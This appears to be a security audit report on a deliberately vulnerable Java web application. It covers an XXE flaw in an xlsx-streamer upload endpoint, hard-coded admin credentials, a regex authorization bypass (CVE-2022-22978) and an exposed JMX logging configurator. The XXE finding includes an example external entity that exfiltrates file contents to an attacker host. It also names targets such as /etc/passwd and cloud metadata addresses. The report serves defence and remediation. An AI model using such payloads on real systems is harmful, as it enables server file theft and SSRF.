### [HIGH] XML External Entity (XXE) Injection via xlsx-streamer StreamingReader on uploaded file
- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java:36`
- **CWE**: CWE-611
- **Evidence**:
```java
    @PostMapping("/readxlsx")
    public void xllx_streamer_xxe(MultipartFile file) throws IOException {
        StreamingReader.builder().open(file.getInputStream());
    }
```
- **Explanation**: The endpoint `/xlsx-streamer/readxlsx` accepts an arbitrary user-supplied `MultipartFile` and passes its raw input stream directly to `com.monitorjbl.xlsx.StreamingReader`. XLSX files are ZIP archives containing XML parts (e.g. `xl/workbook.xml`, `xl/sharedStrings.xml`), and the pre-2.1.0 versions of `xlsx-streamer` configure the underlying XML parser without disabling DTD/external-entity processing. An attacker crafts an `.xlsx` (a ZIP whose `xl/workbook.xml` or another XML part contains a DOCTYPE declaration with an external entity, e.g. `<!ENTITY % xxe SYSTEM "http://attacker/exfil?f=">` or a file:// entity referencing `/etc/passwd`, `WEB-INF/web.xml`, or cloud metadata URLs) and uploads it. The parser resolves the entity during streaming, giving the attacker:

  * local file disclosure on the server (file read via `file://`, `jar://`, classpath resources, secrets in config files),
  * Server-Side Request Forgery — the server issues attacker-directed HTTP requests, useful for internal-network scanning and hitting cloud metadata endpoints (`169.254.169.254`),
  * out-of-band data exfiltration of the parsed content via an external DTD, and
  * potential denial of service (entity-expansion / billion-laughs style or huge entity streams, since `StreamingReader` streams without size limits).

  Because the handler returns `void` and never validates the extension, MIME type, or magic bytes, no attacker interaction beyond a single POST is required. The only reliable fix is upgrading `xlsx-streamer` to 2.1.0 or later (which disables external entities/DTDs in the parser), not input filtering.

## src/main/java/org/joychou/security/WebSecurityConfig.java

### [HIGH] Hard-coded / weak credentials for application users
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:111`
- **CWE**: CWE-798
- **Evidence**:
```
        auth
                .inMemoryAuthentication()
                .withUser("joychou").password("joychou123").roles("USER").and()
                .withUser("admin").password("admin123").roles("USER", "ADMIN");
```
- **Explanation**: The in-memory authentication provider embeds plaintext usernames and passwords directly in the source, including a privileged `admin` account with the weak password `admin123`. Anyone with access to the repository (or who can read compiled classes / decompile the jar) obtains valid credentials and can log in as an administrator, gaining full access to ADMIN-protected functionality. Passwords are also stored unhashed (no `PasswordEncoder`), so they are trivially recoverable.

### [MEDIUM] Authorization bypass via regex request matcher (CVE-2022-22978)
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:79`
- **CWE**: CWE-863
- **Evidence**:
```
                // CVE-2022-22978漏洞代码
                .regexMatchers("/black_path.*").denyAll()    // 如果正则匹配到/black_path，则forbidden
```
- **Explanation**: The protection of `/black_path` relies on a regular-expression matcher (`regexMatchers`) evaluated at the security-filter layer. Regex-based authorization in affected Spring Security versions is susceptible to CVE-2022-22978: the URI used for the regex match can differ from the URI used later by the request handler (e.g. due to normalization/decoding/path-parameter differences), so a crafted URL can slip past the `denyAll()` rule while still being routed to a handler. An unauthenticated attacker can therefore reach the protected `/black_path` endpoints that were meant to be forbidden. Spring Security explicitly recommends not using regex matchers for authorization decisions for exactly this reason; `antMatchers`/`mvcMatchers` with proper normalization should be used instead.

## src/main/resources/logback-online.xml

### [LOW] JMX Logging Reconfiguration Interface Exposed (`jmxConfigurator`)
- **File**: `src/main/resources/logback-online.xml:11`
- **CWE**: CWE-16 (Configuration) / CWE-284 (Improper Access Control)
- **Evidence**:
```
    <jmxConfigurator/>
```
- **Explanation**: The `<jmxConfigurator/>` element registers Logback's `JMXConfigurator` MBean, which exposes log-level mutation and appender configuration operations on the application's JMX agent. The MBean itself performs no authentication or authorization — it relies entirely on the JVM's JMX transport security. In many deployments the JMX/rmi connector is bound on a management port reachable from the internal network (or even `0.0.0.0` with `jmxremote.authenticate=false`, a common default in containers and Spring Boot actuator/Jolokia setups). Anyone able to reach that port can then, at runtime:
  - Set the root/package log level to `DEBUG`/`TRACE`, causing the application to emit request payloads, tokens, SQL statements and other sensitive data to the console/file (information disclosure).
  - Manipulate appender configuration, which can be used to redirect log output and, combined with file appenders, write to attacker-influenced paths (log-flooding / file overwrite / denial of service via disk exhaustion).

  Because this is the "online" (production) logging profile, the management surface is enabled precisely where it is least needed. Removing `<jmxConfigurator/>` from production configurations, or binding the JMX connector to localhost with authentication, eliminates the risk.
